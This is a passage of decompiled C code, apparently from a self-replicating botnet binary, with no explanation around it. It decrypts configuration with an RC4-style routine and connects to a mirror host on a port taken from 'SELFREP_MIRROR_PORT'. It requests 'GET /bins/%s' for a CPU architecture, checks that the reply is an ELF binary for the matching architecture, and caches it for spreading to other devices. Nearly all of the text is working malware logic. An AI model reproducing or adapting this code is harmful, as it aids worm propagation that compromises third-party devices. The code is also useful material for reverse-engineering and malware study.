              *(undefined1 *)((int)local_238 + iVar4) =
                   *(undefined1 *)((int)local_238 + (uint)bVar13);
              cVar16 = cVar2 + cVar16;
              *(char *)((int)local_238 + (uint)bVar13) = cVar1;
              uVar6 = (uVar5 >> 0x1f | uVar5 << 1) ^ 0xd800a4;
              if (-1 < (int)uVar5) {
                uVar6 = uVar5 >> 0x1f | uVar5 << 1;
              }
              uVar5 = uVar6;
              uVar19 = uVar19 - 1;
              uVar6 = *(byte *)((int)local_238 +
                               ((uint)*(byte *)((int)local_238 + (uint)(byte)(cVar16 + bVar13)) +
                                (uint)*(byte *)((int)local_238 + iVar15) & 0xff)) ^ uVar5;
              uVar11 = uVar6 & 0xff;
              *pbVar18 = *pbVar18 ^ (byte)(uVar11 >> 4) ^ ((byte)(uVar6 << 3) | (byte)(uVar11 >> 5))
              ;
              pbVar18 = pbVar18 + 1;
            } while (uVar19 != 0);
          }
          *(undefined1 *)(iVar7 + 0x1e) = 0;
        }
        pbVar18 = *(byte **)(iVar7 + 0x18);
        if (pbVar18 == (byte *)0x0) {
          FUN_0003b4d0(auStack_138);
          *(undefined1 *)(iVar7 + 0x1e) = 1;
        }
        else {
          iVar4 = FUN_000648dc(pbVar18,&local_23c);
          FUN_0003b4d0(auStack_138);
          uVar19 = (uint)*(ushort *)(iVar7 + 0x1c);
          FUN_00037950(local_238,auStack_138,0x100);
          if (uVar19 != 0) {
            iVar15 = 0;
            bVar13 = 0;
            cVar16 = '\0';
            uVar5 = 1;
            do {
              iVar15 = (iVar15 + 1) % 0x100;
              cVar1 = *(char *)((int)local_238 + iVar15);
              bVar13 = cVar1 + bVar13;
              sVar3 = (short)iVar15 + (ushort)bVar13;
              iVar12 = (int)(short)(sVar3 - (sVar3 + ((ushort)(sVar3 >> 0xf) >> 7 & 0xff) & 0xff00))
              ;
              cVar2 = *(char *)((int)local_238 + iVar12);
              *(undefined1 *)((int)local_238 + iVar15) =
                   *(undefined1 *)((int)local_238 + (uint)bVar13);
              cVar16 = cVar2 + cVar16;
              *(char *)((int)local_238 + (uint)bVar13) = cVar1;
              uVar6 = (uVar5 >> 0x1f | uVar5 << 1) ^ 0xd800a4;
              if (-1 < (int)uVar5) {
                uVar6 = uVar5 >> 0x1f | uVar5 << 1;
              }
              uVar19 = uVar19 - 1;
              uVar5 = *(byte *)((int)local_238 +
                               ((uint)*(byte *)((int)local_238 + (uint)(byte)(cVar16 + bVar13)) +
                                (uint)*(byte *)((int)local_238 + iVar12) & 0xff)) ^ uVar6;
              uVar11 = uVar5 & 0xff;
              *pbVar18 = *pbVar18 ^ (byte)(uVar11 >> 4) ^ ((byte)(uVar5 << 3) | (byte)(uVar11 >> 5))
              ;
              uVar5 = uVar6;
              pbVar18 = pbVar18 + 1;
            } while (uVar19 != 0);
          }
          *(undefined1 *)(iVar7 + 0x1e) = 1;
          if ((iVar4 == 1) && (iVar7 = FUN_00064b78(2,1,0), -1 < iVar7)) {
            local_238[0] = ram0x00015c70;
            local_238[1] = DAT_00015c78;
            FUN_00064a78(iVar7,1,0x42,local_238,0x10);
            FUN_00064a78(iVar7,1,0x43,local_238,0x10);
            local_24c = 2;
            iVar4 = FUN_00061d24("SELFREP_MIRROR_PORT");
            if (iVar4 == 0) {
              uVar19 = 0x50;
            }
            else {
              uVar19 = FUN_00068b80();
              if (uVar19 - 0x10000 < 0xffff0001) {
                uVar19 = 0x50;
              }
            }
            local_24a = FUN_00064768(uVar19 & 0xffff);
            local_248 = local_23c;
            local_240 = 0;
            local_244 = 0;
            iVar4 = FUN_000646ac(iVar7,&local_24c);
            if (iVar4 == 0) {
              uVar8 = FUN_000665b4(auStack_138,0xa0,"GET /bins/%s HTTP/1.0\r\nHost: x\r\n\r\n",
                                   pcVar17);
              FUN_00064a14(iVar7,auStack_138,uVar8);
              pcVar9 = (char *)thunk_FUN_00062e90(0x80000);
              if (pcVar9 != (char *)0x0) {
                uVar19 = 0;
                do {
                  uVar6 = uVar19;
                  uVar5 = FUN_000649b4(iVar7,pcVar9 + uVar6,0x80000 - uVar6,0);
                  if ((int)uVar5 < 1) {
                    FUN_0006b6d4(iVar7);
                    if (((int)uVar6 < 1) || (uVar19 = uVar6, uVar6 < 4)) goto LAB_00056a24;
                    goto LAB_0005696c;
                  }
                  uVar19 = uVar5 + uVar6;
                } while ((int)uVar19 < 0x80000);
                FUN_0006b6d4(iVar7);
LAB_0005696c:
                iVar7 = 0;
                do {
                  if ((pcVar9[iVar7] == '\r') && (pcVar14 = pcVar9 + iVar7, pcVar14[1] == '\n')) {
                    pcVar10 = pcVar14 + 2;
                    if (*pcVar10 == '\r') {
                      pcVar14 = (char *)(uint)(byte)pcVar14[3];
                    }
                    if (*pcVar10 == '\r' && pcVar14 == (char *)0xa) {
                      uVar19 = (uVar19 - iVar7) - 4;
                      pcVar14 = pcVar9 + iVar7 + 4;
                      goto LAB_000569d4;
                    }
                  }
                  iVar7 = iVar7 + 1;
                  pcVar14 = pcVar9;
                  if (uVar6 + (uVar5 & ~((int)uVar5 >> 0x1f)) + -3 == iVar7) {
LAB_000569d4:
                    if ((0xffff < (int)uVar19) &&
                       (pcVar10 = (char *)thunk_FUN_00062e90(uVar19), pcVar10 != (char *)0x0)) {
                      FUN_00037950(pcVar10,pcVar14,uVar19);
                      thunk_FUN_000623e0(pcVar9);
                      cVar16 = *pcVar10;
                      bVar20 = cVar16 == '\x7f';
                      if (bVar20) {
                        cVar16 = pcVar10[1];
                      }
                      pcVar9 = pcVar10;
                      if (bVar20 && cVar16 == 'E') {
                        cVar16 = pcVar10[2];
                        bVar20 = cVar16 == 'L';
                        if (bVar20) {
                          cVar16 = pcVar10[3];
                        }
                        if (bVar20 && cVar16 == 'F') {
                          uVar5 = (uint)*(ushort *)(pcVar10 + 0x12);
                          if (pcVar10[5] == '\x02') {
                            uVar5 = (uVar5 << 0x18 |
                                    (uint)(*(ushort *)(pcVar10 + 0x12) >> 8) << 0x10) >> 0x10;
                          }
                          iVar7 = FUN_00069db4(pcVar17,&DAT_000149aa);
                          if (iVar7 == 0) {
                            uVar6 = 3;
                          }
                          else {
                            iVar7 = FUN_00069db4(pcVar17,&DAT_00014b82);
                            if (iVar7 == 0) {
                              uVar6 = 0x3e;
                            }
                            else {
                              iVar7 = FUN_00069db4(pcVar17,&DAT_000129df);
                              uVar6 = 8;
                              if ((((iVar7 != 0) &&
                                   (iVar7 = FUN_00069db4(pcVar17,&DAT_0001385a), iVar7 != 0)) &&
                                  (iVar7 = FUN_00069db4(pcVar17,"mips64"), iVar7 != 0)) &&
                                 (iVar7 = FUN_00069db4(pcVar17,"mips64el"), iVar7 != 0)) {
                                iVar7 = FUN_00069db4(pcVar17,"arm64");
                                if (iVar7 == 0) {
                                  uVar6 = 0xb7;
                                }
                                else {
                                  iVar7 = FUN_00069db4(pcVar17,&DAT_000140ce);
                                  uVar6 = 0x28;
                                  if (iVar7 == 0) {
                                    uVar6 = 0x14;
                                  }
                                }
                              }
                            }
                          }
                          if (((uVar6 == uVar5) &&
                              (((uVar5 = DAT_0009226c % 3, (&DAT_00091e08)[uVar5 * 9] == 0 ||
                                (uVar5 = (DAT_0009226c + 1) % 3, (&DAT_00091e08)[uVar5 * 9] == 0))
                               || (uVar5 = (DAT_0009226c + 2) % 3, (&DAT_00091e08)[uVar5 * 9] == 0))
                              )) && (uVar5 != 0xffffffff && (int)(uVar5 + 1) < 0 == SCARRY4(uVar5,1)
                                    )) {
                            iVar7 = 1;
                            if (1 < uVar5) {
                              iVar7 = -2;
                            }
                            DAT_0009226c = uVar5 + iVar7;
                            if ((&DAT_00091e00)[uVar5 * 9] != 0) {
                              thunk_FUN_000623e0();
                            }
                            *(undefined4 *)(&DAT_00091dfc + uVar5 * 0x24) = 0;
                            (&DAT_00091e04)[uVar5 * 9] = uVar19;
                            (&DAT_00091e00)[uVar5 * 9] = (int)pcVar10;
                            (&DAT_00091e08)[uVar5 * 9] = 1;
                            FUN_0006a1c8(&DAT_00091de8 + uVar5 * 0x24,pcVar17,0x17);
                            *(char **)(param_1 + 0x438) = pcVar10;
                            *(uint *)(param_1 + 0x43c) = uVar19;
                            *(uint *)(param_1 + 0x440) = uVar5;
                            return 1;
                          }
                        }
                      }
                    }
LAB_00056a24:
                    thunk_FUN_000623e0(pcVar9);
                    return 0;
                  }
                } while( true );
              }
            }
            FUN_0006b6d4(iVar7);
            return 0;
          }
        }
        return 0;
      }
      iVar4 = 2;
    }
    else {
      iVar4 = 1;
    }
  }
  else {
    iVar4 = 0;
  }
  *(int *)(param_1 + 0x440) = iVar4;
  uVar8 = (&DAT_00091e04)[iVar4 * 9];
  iVar15 = (&DAT_00091e08)[iVar4 * 9];
  *(int *)(param_1 + 0x438) = iVar7;
  *(undefined4 *)(param_1 + 0x43c) = uVar8;
  (&DAT_00091e08)[iVar4 * 9] = iVar15 + 1;
  return 1;
}

